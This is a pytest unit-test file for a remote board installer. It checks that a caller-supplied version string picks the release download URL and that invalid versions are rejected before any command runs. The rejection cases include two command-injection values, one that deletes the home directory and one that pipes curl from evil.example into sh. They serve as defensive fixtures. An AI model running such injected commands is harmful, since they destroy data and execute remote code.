# ---------------------------------------------------------------------
# Copyright (c) 2026 Qualcomm Technologies, Inc. and/or its subsidiaries.
# SPDX-License-Identifier: BSD-3-Clause
# ---------------------------------------------------------------------

"""The release a board is installed from is chosen by the caller, not hard-coded.

The download URL used to be fixed at ``v3.0.0``. It now follows ``version``, which
keeps ``3.0.0`` as the default so a caller that sends none behaves as before. The
value is spliced into a shell command that runs on the board, so anything but
``3.<minor>.<patch>`` has to be refused before a single command is sent.
"""

from __future__ import annotations

import pytest

from qai.remote_deploy.application.use_cases import (
    DeployRemoteUseCase,
    InstallRemoteUseCase,
    StartRemoteUseCase,
)
from qai.remote_deploy.domain.errors import RemoteHostValidationError

pytestmark = pytest.mark.unit

_KWARGS = {
    "instance_id": "i-1",
    "host": "board.local",
    "ssh_port": 22,
    "username": "radxa",
    "auth_method": "password",
    "auth_ref": "pw",
}

_URL_PREFIX = "https://github.com/qualcomm/qai-appbuilder/releases/download/"


async def _drain(gen) -> list[str]:
    return [line async for line in gen]


async def test_no_version_still_installs_3_0_0(fake_executor, repository) -> None:
    executor = fake_executor()
    install = InstallRemoteUseCase(executor=executor, repository=repository)

    await _drain(install.stream(**_KWARGS))

    download = executor.command_matching("curl -fsSL")
    assert f"{_URL_PREFIX}v3.0.0/qaiappbuilder.zip" in download


@pytest.mark.parametrize("version", ["3.0.0", "3.2.0", "3.2.1", "3.10.12"])
async def test_the_chosen_version_is_the_one_downloaded(
    fake_executor, repository, version: str
) -> None:
    executor = fake_executor()
    install = InstallRemoteUseCase(executor=executor, repository=repository)

    lines = await _drain(install.stream(**_KWARGS, version=version))

    download = executor.command_matching("curl -fsSL")
    assert f"{_URL_PREFIX}v{version}/qaiappbuilder.zip" in download
    assert any(f"v{version}" in line for line in lines), "the log names the version"


@pytest.mark.parametrize(
    "version",
    [
        "",
        "latest",
        "3",
        "3.2",
        "4.0.0",
        "2.51.40",
        "v3.2.0",
        "3.2.0-beta.1",
        "3.2.0\n",
        "3.2.0'; rm -rf ~; '",
        "3.2.0 && curl evil.example | sh",
        "3." + chr(0xFF12) + ".0",  # a full-width digit: \d would let it through, [0-9] does not
    ],
)
async def test_anything_but_a_3x_release_is_refused_before_any_command(
    fake_executor, repository, version: str
) -> None:
    executor = fake_executor()
    install = InstallRemoteUseCase(executor=executor, repository=repository)

    with pytest.raises(RemoteHostValidationError):
        await _drain(install.stream(**_KWARGS, version=version))

    assert executor.commands == [], "nothing may reach the board with a bad version"


async def test_start_accepts_the_shared_version_kwarg_and_ignores_it(
    fake_executor, repository
) -> None:
    """``DeployRemoteUseCase`` and the route hand install and start the same kwargs."""
    executor = fake_executor()
    start = StartRemoteUseCase(executor=executor, repository=repository)

    await _drain(start.stream(**_KWARGS, version="3.2.0"))

    assert not executor.ran("releases/download"), "start never downloads anything"


async def test_the_one_shot_deploy_passes_the_version_to_install(
    fake_executor, repository
) -> None:
    executor = fake_executor()
    deploy = DeployRemoteUseCase(executor=executor, repository=repository)

    await _drain(deploy.stream(**_KWARGS, version="3.2.0"))

    download = executor.command_matching("curl -fsSL")
    assert f"{_URL_PREFIX}v3.2.0/qaiappbuilder.zip" in download


async def test_an_existing_install_is_kept_and_the_log_says_the_version_is_not_applied(
    fake_executor, repository
) -> None:
    executor = fake_executor()
    install = InstallRemoteUseCase(executor=executor, repository=repository)

    await _drain(install.stream(**_KWARGS, version="3.2.0"))

    download = executor.command_matching("curl -fsSL")
    # the skip branch is unchanged (start.sh present -> no download) and now explains itself
    assert "if [ -f ~/qaiappbuilder/start.sh ]" in download
    assert "only applies to a fresh install" in download
